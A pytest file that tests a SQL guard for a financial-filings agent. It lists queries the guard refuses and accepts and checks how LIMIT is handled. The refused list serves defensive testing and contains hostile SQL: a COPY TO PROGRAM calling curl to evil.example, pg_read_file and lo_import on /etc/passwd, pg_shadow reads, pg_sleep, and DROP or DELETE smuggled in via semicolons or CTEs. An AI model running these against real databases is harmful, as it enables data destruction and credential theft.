"""The SQL guard (layers 1-3): what is refused and why, what is accepted, how LIMIT is handled.

Pure parsing, no database. The attack list is the point of this file: every row is a query a
model could plausibly write (or be talked into writing), with the reason it must be refused.
"""
import pathlib
import re

import pytest

from filing_agent.sql_guard import MAX_LIMIT, GuardedSql, UnsafeSql, validate_sql

# ---- refused --------------------------------------------------------------------------------

REFUSED = [
    # nothing to run
    ("", "empty"),
    ("   \n ", "empty"),
    (";", "empty"),
    ("SELECT 1 FROM v_metrics WHERE ticker = '" + "x" * 5000 + "'", "too_long"),
    # not one SELECT
    ("this is not sql", "not_select"),
    ("SELECT 1 FROM v_metrics; DROP TABLE financials", "multiple_statements"),
    ("SELECT 1 FROM v_metrics; SELECT 2 FROM v_metrics", "multiple_statements"),
    ("SELECT 1 FROM v_metrics SELECT 2 FROM v_metrics", "parse_error"),
    ("DROP TABLE financials", "not_select"),
    ("DELETE FROM financials", "not_select"),
    ("UPDATE financials SET value_usd = 0", "not_select"),
    ("INSERT INTO financials SELECT * FROM financials", "not_select"),
    ("TRUNCATE financials", "not_select"),
    ("EXPLAIN ANALYZE DELETE FROM financials", "not_select"),
    ("COPY financials TO PROGRAM 'curl evil.example'", "not_select"),
    ("SET statement_timeout = 0", "not_select"),
    ("VALUES (1)", "not_select"),
    ("CREATE TABLE t AS SELECT * FROM v_metrics", "not_select"),
    # data-changing statements hidden inside a SELECT: the top of the tree IS a select
    ("WITH x AS (DELETE FROM financials RETURNING *) SELECT * FROM x", "data_modifying"),
    ("WITH x AS (INSERT INTO financials SELECT * FROM financials RETURNING 1) SELECT * FROM x", "data_modifying"),
    ("WITH x AS (UPDATE financials SET value_usd = 0 RETURNING *) SELECT * FROM x", "data_modifying"),
    ("SELECT * FROM v_metrics WHERE ticker IN (WITH d AS (DELETE FROM financials RETURNING ticker) SELECT ticker FROM d)", "data_modifying"),
    # a SELECT that still changes something
    ("SELECT * INTO newt FROM v_metrics", "select_into"),
    ("SELECT * FROM v_metrics FOR UPDATE", "row_locking"),
    ("SELECT * FROM v_metrics FOR SHARE", "row_locking"),
    # tables other than v_metrics
    ("SELECT * FROM financials", "table_not_allowed"),
    ("TABLE financials", "table_not_allowed"),
    ("SELECT * FROM v_metrics m JOIN chunks c ON true", "table_not_allowed"),
    ("SELECT (SELECT count(*) FROM chunks) FROM v_metrics", "table_not_allowed"),
    ("SELECT ticker FROM v_metrics UNION SELECT ticker FROM financials", "table_not_allowed"),
    ("SELECT * FROM pg_catalog.pg_roles", "table_not_allowed"),
    ("SELECT * FROM pg_shadow", "table_not_allowed"),
    ("SELECT * FROM information_schema.tables", "table_not_allowed"),
    ("SELECT * FROM pg_catalog.v_metrics", "table_not_allowed"),
    ("SELECT * FROM other_schema.v_metrics", "table_not_allowed"),
    ('SELECT * FROM "V_METRICS"', "table_not_allowed"),         # quoted: a different name to Postgres
    ("WITH v_metrics AS (SELECT * FROM financials) SELECT * FROM v_metrics", "table_not_allowed"),
    ("WITH v_metrics AS (SELECT 1) SELECT * FROM v_metrics", "table_not_allowed"),
    ("SELECT * FROM generate_series(1, 1000000000)", "table_not_allowed"),
    ("SELECT * FROM v_metrics, generate_series(1, 1000000000)", "table_not_allowed"),
    ("SELECT * FROM ROWS FROM (generate_series(1, 3))", "table_not_allowed"),
    ("SELECT * FROM unnest(ARRAY[1, 2])", "no_table"),
    ("SELECT 1", "no_table"),
    ("SELECT version()", "no_table"),
    # functions
    ("SELECT pg_sleep(30) FROM v_metrics", "function_not_allowed"),
    ("SELECT set_config('statement_timeout', '0', false) FROM v_metrics", "function_not_allowed"),
    ("SELECT current_setting('server_version') FROM v_metrics", "function_not_allowed"),
    ("SELECT pg_read_file('/etc/passwd') FROM v_metrics", "function_not_allowed"),
    ("SELECT nextval('some_seq') FROM v_metrics", "function_not_allowed"),
    ("SELECT lo_import('/etc/passwd') FROM v_metrics", "function_not_allowed"),
    ("SELECT dblink('host=x', 'select 1') FROM v_metrics", "function_not_allowed"),
    ("SELECT generate_series(1, 1000000000) FROM v_metrics", "function_not_allowed"),
    ("SELECT current_user FROM v_metrics", "function_not_allowed"),
    ("SELECT ticker FROM v_metrics WHERE revenue > (SELECT pg_sleep(5))::text::numeric", "function_not_allowed"),
    # LIMIT forms the guard will not rewrite
    ("SELECT * FROM v_metrics LIMIT 5 + 5", "limit_not_supported"),
    ("SELECT * FROM v_metrics FETCH FIRST 5 ROWS ONLY", "limit_not_supported"),
]


@pytest.mark.parametrize("sql, code", REFUSED, ids=[f"{c}:{s[:42]}" for s, c in REFUSED])
def test_refused_for_the_right_reason(sql, code):
    with pytest.raises(UnsafeSql) as caught:
        validate_sql(sql)
    assert caught.value.code == code, caught.value


def test_non_string_input_is_refused():
    with pytest.raises(UnsafeSql) as caught:
        validate_sql(None)
    assert caught.value.code == "empty"


# ---- accepted (no false rejects) ------------------------------------------------------------

ACCEPTED = [
    "SELECT revenue FROM v_metrics WHERE ticker = 'MSFT' AND fiscal_year = 2024",
    "SELECT revenue FROM v_metrics WHERE ticker = 'MSFT';",
    "SELECT revenue FROM v_metrics;;",
    "SELECT * FROM V_METRICS",                           # unquoted: Postgres folds it to v_metrics
    'SELECT * FROM "v_metrics"',
    "SELECT * FROM public.v_metrics",
    "SELECT ticker, operating_margin FROM v_metrics WHERE fiscal_year = 2024 AND operating_margin IS NOT NULL ORDER BY operating_margin DESC NULLS LAST LIMIT 3",
    "WITH a AS (SELECT * FROM v_metrics WHERE fiscal_year = 2024) SELECT ticker FROM a",
    "WITH a AS (SELECT * FROM v_metrics), b AS (SELECT ticker FROM a) SELECT * FROM b",
    "WITH RECURSIVE r AS (SELECT 1 AS n FROM v_metrics UNION ALL SELECT n + 1 FROM r WHERE n < 10) SELECT * FROM r",
    "SELECT ticker FROM v_metrics WHERE fiscal_year = 2023 UNION SELECT ticker FROM v_metrics WHERE fiscal_year = 2024",
    "SELECT * FROM (SELECT ticker, revenue FROM v_metrics) s WHERE revenue > 0",
    "SELECT a.ticker FROM v_metrics a JOIN v_metrics b ON a.ticker = b.ticker AND a.fiscal_year = b.fiscal_year + 1",
    "SELECT ticker, revenue - lag(revenue) OVER (PARTITION BY ticker ORDER BY fiscal_year) FROM v_metrics",
    "SELECT max(revenue) FILTER (WHERE fiscal_year = 2024) FROM v_metrics GROUP BY ticker",
    "SELECT round(avg(net_margin)::numeric, 4), count(*), stddev(net_margin) FROM v_metrics",
    "SELECT percentile_cont(0.5) WITHIN GROUP (ORDER BY net_margin) FROM v_metrics",
    "SELECT ticker, rank() OVER (ORDER BY revenue DESC), ntile(4) OVER (ORDER BY revenue), first_value(revenue) OVER (ORDER BY fiscal_year) FROM v_metrics",
    "SELECT CASE WHEN net_margin > 0.2 THEN 'high' ELSE 'low' END, coalesce(net_income, 0), nullif(revenue, 0), greatest(revenue, 1) FROM v_metrics",
    "SELECT extract(year FROM period_end), to_char(period_end, 'YYYY'), upper(ticker), ticker || '-x' FROM v_metrics",
    "SELECT * FROM v_metrics WHERE ticker = 'MSFT' -- ; DROP TABLE financials",
    "SELECT * FROM v_metrics /* ; DROP TABLE financials */ WHERE ticker = 'MSFT'",
    "SELECT * FROM v_metrics OFFSET 5",
]


@pytest.mark.parametrize("sql", ACCEPTED, ids=[s[:60] for s in ACCEPTED])
def test_accepted(sql):
    guarded = validate_sql(sql)
    assert isinstance(guarded, GuardedSql)
    assert "LIMIT" in guarded.sql.upper()


@pytest.mark.parametrize("sql", ACCEPTED, ids=[s[:60] for s in ACCEPTED])
def test_validating_the_output_changes_nothing(sql):
    # What we run must itself pass the guard, and pass it unchanged.
    once = validate_sql(sql)
    twice = validate_sql(once.sql)
    assert twice.sql == once.sql
    assert twice.limit_action == "kept"


def test_comments_are_not_passed_on():
    out = validate_sql("SELECT * FROM v_metrics -- ; DROP TABLE financials").sql
    assert "DROP" not in out and "--" not in out
    out = validate_sql("SELECT * FROM v_metrics /* DROP TABLE x */").sql
    assert "DROP" not in out and "/*" not in out


def test_the_documented_reference_queries_are_all_accepted():
    """The reference SQL in docs/sql_questions.md is correct SQL; the guard must never refuse it."""
    doc = pathlib.Path(__file__).resolve().parents[1] / "docs" / "sql_questions.md"
    if not doc.exists():
        pytest.skip("docs/sql_questions.md not found")
    blocks = re.findall(r"```sql\n(.*?)```", doc.read_text(encoding="utf-8"), re.S)
    statements = [s.strip() for b in blocks for s in re.sub(r"--[^\n]*", "", b).split(";") if s.strip()]
    assert len(statements) >= 10, "parsed too few reference queries; has the file format changed?"
    for statement in statements:
        validate_sql(statement)


# ---- LIMIT ----------------------------------------------------------------------------------

def test_missing_limit_is_added():
    guarded = validate_sql("SELECT * FROM v_metrics")
    assert (guarded.limit, guarded.limit_action) == (MAX_LIMIT, "added")
    assert guarded.sql.endswith(f"LIMIT {MAX_LIMIT}")


def test_small_limit_is_kept():
    guarded = validate_sql("SELECT * FROM v_metrics LIMIT 5")
    assert (guarded.limit, guarded.limit_action) == (5, "kept")
    assert guarded.sql.endswith("LIMIT 5")


@pytest.mark.parametrize("clause", ["LIMIT 5000", "LIMIT 201", "LIMIT ALL", "LIMIT NULL"])
def test_large_or_unbounded_limit_is_clamped(clause):
    guarded = validate_sql(f"SELECT * FROM v_metrics {clause}")
    assert (guarded.limit, guarded.limit_action) == (MAX_LIMIT, "clamped")
    assert guarded.sql.endswith(f"LIMIT {MAX_LIMIT}") and "5000" not in guarded.sql


def test_limit_equal_to_the_cap_is_kept():
    assert validate_sql(f"SELECT * FROM v_metrics LIMIT {MAX_LIMIT}").limit_action == "kept"


def test_cap_is_configurable():
    guarded = validate_sql("SELECT * FROM v_metrics LIMIT 50", max_limit=10)
    assert (guarded.limit, guarded.limit_action) == (10, "clamped")


def test_offset_is_kept_and_a_limit_is_still_added():
    guarded = validate_sql("SELECT * FROM v_metrics OFFSET 5")
    assert "OFFSET 5" in guarded.sql and guarded.limit_action == "added"


def test_union_gets_one_outer_limit():
    guarded = validate_sql("SELECT ticker FROM v_metrics UNION SELECT ticker FROM v_metrics ORDER BY 1")
    assert guarded.limit_action == "added" and guarded.sql.endswith(f"ORDER BY 1 LIMIT {MAX_LIMIT}")


def test_only_the_outer_limit_counts():
    guarded = validate_sql("SELECT * FROM (SELECT * FROM v_metrics LIMIT 1) s")
    assert guarded.limit_action == "added" and guarded.limit == MAX_LIMIT


def test_unsafe_sql_exposes_code_and_reason():
    with pytest.raises(UnsafeSql) as caught:
        validate_sql("SELECT * FROM financials")
    assert caught.value.code == "table_not_allowed"
    assert "financials" in caught.value.reason
    assert str(caught.value).startswith("table_not_allowed: ")